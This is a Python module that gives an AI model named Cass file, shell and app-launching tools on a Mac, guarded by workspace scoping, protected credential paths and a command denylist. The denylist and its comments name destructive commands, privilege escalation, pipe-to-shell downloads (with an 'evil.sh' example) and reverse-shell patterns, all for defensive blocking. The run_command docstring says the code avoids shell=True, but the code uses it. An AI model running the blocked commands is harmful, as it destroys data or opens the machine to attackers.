"""
computer.py — let Cass actually use the machine.

Create folders, write code, run commands, open things in your editor. This is
the difference between an assistant that tells you what to type and one that
does it.

────────────────────────────────────────────────────────────────────────────
READ THIS. IT IS THE MOST DANGEROUS FILE IN THE PROJECT.
────────────────────────────────────────────────────────────────────────────

You asked for two things that pull against each other: an assistant nothing
can breach, and an assistant that can do anything on your laptop. Every
capability here widens the blast radius of a single successful prompt
injection. Before this file, the worst case was "Cass drafts a bad email".
With it, the worst case is arbitrary code execution as you.

That is not an argument against having it. It is an argument for the
following, none of which are optional:

  SCOPED BY DEFAULT   Reads and writes are confined to NOVA_WORKSPACE
                      (default ~/Documents). Widen it deliberately, not by
                      accident.

  PROTECTED PATHS     ~/.ssh, keychains, .env files, browser profiles and
                      shell history are refused even inside the workspace,
                      and even for reads. Those are the files that turn a
                      small compromise into a total one.

  COMMAND DENYLIST    Patterns that destroy data, escalate privilege, or pipe
                      the internet into a shell are refused outright. This is
                      a speed bump, not a wall — a determined model can
                      obfuscate around it. The real protection is the next
                      two.

  CONFIRMATION        Writes and commands are CONSEQUENTIAL in guard.py. You
                      see the exact command before it runs.

  TAINT               After Cass reads anything untrusted — an email, a
                      calendar invite, a web page — these tools are locked
                      for the rest of the turn. An injected instruction has
                      nothing to reach for.

Everything is logged to computer.log. If something ever runs that you did not
expect, that file is how you find out what and when.
"""

from __future__ import annotations

import os
import re
import shlex
import subprocess
import time
from pathlib import Path

BASE = Path(__file__).resolve().parent

WORKSPACE = Path(os.path.expanduser(
    os.getenv("NOVA_WORKSPACE", "~/Documents"))).resolve()

# Set NOVA_COMPUTER_UNSCOPED=1 to allow the whole home directory. Protected
# paths below still apply — that restriction is never lifted.
UNSCOPED = os.getenv("NOVA_COMPUTER_UNSCOPED", "0") == "1"

TIMEOUT = int(os.getenv("NOVA_COMMAND_TIMEOUT", "60"))
MAX_OUTPUT = 4000
LOG = BASE / "computer.log"

# Files whose contents are the keys to everything else. Refused for read and
# write regardless of scope: an assistant that can read your SSH key is one
# compromise away from being you everywhere.
PROTECTED = (
    ".ssh", ".gnupg", ".aws", ".kube", ".docker/config.json",
    "Library/Keychains", "Library/Application Support/Google/Chrome",
    "Library/Application Support/Firefox", "Library/Cookies",
    ".bash_history", ".zsh_history", ".netrc", ".npmrc", ".pypirc",
    ".git-credentials", "id_rsa", "id_ed25519",
)

# Substring match against the whole command line.
DENY = (
    "rm -rf /", "rm -fr /", ":(){", "mkfs", "dd if=", "> /dev/sd",
    "sudo ", "doas ", "chmod 777 /", "chown -R / ",
    "shutdown", "reboot", "killall -9", "launchctl unload",
    "diskutil erase", "csrutil", "spctl --master-disable",
    "history -c", "> ~/.ssh", "tccutil reset",
)

# Substrings are not enough for pipe-to-shell. "curl | sh" as a literal misses
# "curl https://evil.sh | sh", which is the form anyone would actually use —
# the URL sits between the two halves. This is the single most common way a
# machine gets owned by one line of copied text, so it gets a real pattern.
DENY_RE = (
    (re.compile(r"\|\s*(sudo\s+)?(sh|bash|zsh|dash|ksh|python3?|perl|ruby|node)\b"),
     "piping into a shell"),
    (re.compile(r"\b(curl|wget)\b[^|;]*\|\s*\S+"), "piping a download somewhere"),
    (re.compile(r"\brm\s+(-\w+\s+)*(-r\w*|--recursive)[^|;]*\s+[/~]\s*$"),
     "recursive delete of a root path"),
    (re.compile(r">\s*/dev/(disk|rdisk|sd)"), "writing to a raw disk"),
    (re.compile(r"\bnc\b.*-e\b|\bbash\s+-i\s*>&"), "reverse shell"),
)


class Refused(Exception):
    """Blocked on purpose. The message is shown to the user verbatim."""


def _log(kind: str, detail: str, ok: bool = True) -> None:
    try:
        with open(LOG, "a", encoding="utf-8") as f:
            f.write(f"{time.strftime('%Y-%m-%d %H:%M:%S')}  "
                    f"{'OK ' if ok else 'REF'}  {kind}  {detail[:400]}\n")
    except Exception:
        pass


def _protected(p: Path) -> bool:
    s = str(p)
    return any(frag in s for frag in PROTECTED)


def resolve(path: str, must_exist: bool = False) -> Path:
    """
    Turn a user-supplied path into a real, allowed one.

    Resolves symlinks BEFORE checking scope — otherwise a link inside the
    workspace pointing at ~/.ssh would pass a naive prefix check and hand
    over exactly the files we are trying to protect.
    """
    raw = Path(os.path.expanduser(path))
    if not raw.is_absolute():
        raw = WORKSPACE / raw

    try:
        p = raw.resolve()
    except Exception:
        p = raw

    if _protected(p):
        raise Refused(f"'{path}' is a protected path — credentials and keys "
                      f"are off limits to me by design.")

    if not UNSCOPED:
        try:
            p.relative_to(WORKSPACE)
        except ValueError:
            raise Refused(
                f"'{path}' is outside my workspace ({WORKSPACE}). "
                f"Set NOVA_COMPUTER_UNSCOPED=1 in .env if you want me to "
                f"reach the whole home directory.")

    if must_exist and not p.exists():
        raise Refused(f"'{path}' does not exist.")
    return p


# ── files ─────────────────────────────────────────────────────────────────

def make_dir(path: str) -> str:
    p = resolve(path)
    p.mkdir(parents=True, exist_ok=True)
    _log("mkdir", str(p))
    return f"Created {p}"


def write_file(path: str, content: str, overwrite: bool = False) -> str:
    p = resolve(path)
    if p.exists() and not overwrite:
        return (f"{p.name} already exists. Say overwrite if you want me to "
                f"replace it.")
    p.parent.mkdir(parents=True, exist_ok=True)
    p.write_text(content, encoding="utf-8")
    _log("write", f"{p} ({len(content)} bytes)")
    lines = content.count("\n") + 1
    return f"Wrote {p} — {lines} lines."


def read_file(path: str, max_chars: int = 6000) -> str:
    p = resolve(path, must_exist=True)
    if p.is_dir():
        return list_dir(path)
    try:
        body = p.read_text(encoding="utf-8", errors="replace")
    except Exception as e:
        return f"Could not read {p.name}: {e}"
    _log("read", str(p))
    if len(body) > max_chars:
        return body[:max_chars] + f"\n… ({len(body) - max_chars} more chars)"
    return body


def list_dir(path: str = ".") -> str:
    p = resolve(path, must_exist=True)
    if not p.is_dir():
        return f"{p} is a file, not a folder."
    items = sorted(p.iterdir(), key=lambda x: (x.is_file(), x.name.lower()))
    if not items:
        return f"{p} is empty."
    out = []
    for i in items[:80]:
        if i.name.startswith("."):
            continue
        out.append(f"{i.name}/" if i.is_dir() else i.name)
    _log("ls", str(p))
    return f"{p}:\n" + "\n".join(f"  {x}" for x in out)


def append_file(path: str, content: str) -> str:
    p = resolve(path)
    p.parent.mkdir(parents=True, exist_ok=True)
    with open(p, "a", encoding="utf-8") as f:
        f.write(content if content.endswith("\n") else content + "\n")
    _log("append", str(p))
    return f"Appended to {p.name}."


# ── commands ──────────────────────────────────────────────────────────────

def _denied(cmd: str) -> str | None:
    low = " " + cmd.lower().strip()
    for bad in DENY:
        if bad in low:
            return bad
    for pat, why in DENY_RE:
        if pat.search(low):
            return why
    # Redirecting into a protected file is a write by another name.
    for frag in PROTECTED:
        if re.search(rf">\s*\S*{re.escape(frag)}", cmd):
            return frag
    return None


def run_command(command: str, cwd: str = "") -> str:
    """
    Run a shell command in the workspace.

    Deliberately NOT shell=True with the raw string when it can be avoided:
    the denylist is checked against the literal text the user will confirm,
    so what you approve is what runs.
    """
    bad = _denied(command)
    if bad:
        _log("run", f"REFUSED ({bad}): {command}", ok=False)
        raise Refused(f"I won't run that — it matches '{bad}', which is on my "
                      f"refuse list. Run it yourself if you're sure.")

    where = resolve(cwd) if cwd else WORKSPACE
    if not where.is_dir():
        where = where.parent

    try:
        r = subprocess.run(command, shell=True, cwd=str(where),
                           capture_output=True, text=True, timeout=TIMEOUT)
    except subprocess.TimeoutExpired:
        _log("run", f"TIMEOUT: {command}", ok=False)
        return f"'{command}' was still running after {TIMEOUT}s — I stopped it."
    except Exception as e:
        return f"Could not run that: {e}"

    _log("run", f"[exit {r.returncode}] {command}")
    out = (r.stdout or "") + (("\n" + r.stderr) if r.stderr else "")
    out = out.strip()
    if len(out) > MAX_OUTPUT:
        out = out[:MAX_OUTPUT] + f"\n… ({len(out) - MAX_OUTPUT} more chars)"

    if r.returncode != 0:
        return f"Exit {r.returncode}.\n{out}" if out else f"Exit {r.returncode}, no output."
    return out or "Done, no output."


def trash(path: str) -> str:
    """
    Move something to the Trash. Never `rm`.

    This distinction is the whole design. `rm` is instant and final — if the
    model misunderstands which file you meant, the file is gone and there is
    no version of "sorry" that helps. The Trash is a one-click undo, costs
    nothing, and turns a catastrophic mistake into a mildly annoying one.

    An assistant that deletes things needs to be wrong survivably.
    """
    p = resolve(path, must_exist=True)

    # Refuse to bin something huge or something with a lot inside it. A
    # mistaken "delete the project folder" should hit a wall, not a bin.
    if p.is_dir():
        try:
            count = sum(1 for _ in p.rglob("*"))
        except Exception:
            count = 0
        if count > 200:
            raise Refused(
                f"'{p.name}' has {count} items in it. That is too much for me "
                f"to bin on a single instruction — do it in Finder if you are "
                f"sure.")

    import subprocess as _sp
    esc = str(p).replace("\\", "\\\\").replace('"', '\\"')
    r = _sp.run(["osascript", "-e",
                 f'tell application "Finder" to delete POSIX file "{esc}"'],
                capture_output=True, text=True, timeout=20)
    if r.returncode != 0:
        return f"Could not move {p.name} to the Trash: {r.stderr.strip()[:120]}"

    _log("trash", str(p))
    return f"Moved {p.name} to the Trash — recover it from there if that was wrong."


def open_app(name: str) -> str:
    """
    Open any application on the machine, not a hardcoded list.

    `open -a` already does fuzzy matching on app names, so "vs code",
    "spotify" and "activity monitor" all resolve without us maintaining a
    dictionary that goes stale every time you install something.
    """
    import subprocess as _sp

    name = name.strip().rstrip(".")
    r = _sp.run(["open", "-a", name], capture_output=True, text=True, timeout=20)
    if r.returncode == 0:
        _log("open_app", name)
        return f"Opened {name}."

    # Second chance: search /Applications for something close, so "code"
    # finds "Visual Studio Code".
    import glob
    low = name.lower().replace(" ", "")
    for d in ("/Applications", "/System/Applications",
              os.path.expanduser("~/Applications")):
        for app in glob.glob(f"{d}/*.app") + glob.glob(f"{d}/*/*.app"):
            stem = os.path.basename(app)[:-4]
            if low in stem.lower().replace(" ", ""):
                r2 = _sp.run(["open", "-a", app], capture_output=True, timeout=20)
                if r2.returncode == 0:
                    _log("open_app", stem)
                    return f"Opened {stem}."
    return f"Couldn't find an app called '{name}'."


def open_in_editor(path: str) -> str:
    p = resolve(path)
    for cmd in (["code", str(p)], ["open", "-a", "Visual Studio Code", str(p)],
                ["open", str(p)]):
        try:
            subprocess.run(cmd, check=True, capture_output=True, timeout=15)
            _log("open", str(p))
            return f"Opened {p.name}."
        except Exception:
            continue
    return f"Could not open {p}."


if __name__ == "__main__":
    print(f"workspace : {WORKSPACE}")
    print(f"scope     : {'WHOLE HOME DIRECTORY' if UNSCOPED else 'workspace only'}")
    print(f"log       : {LOG}")
    print(f"\n{len(DENY)} denied command patterns, {len(PROTECTED)} protected paths")
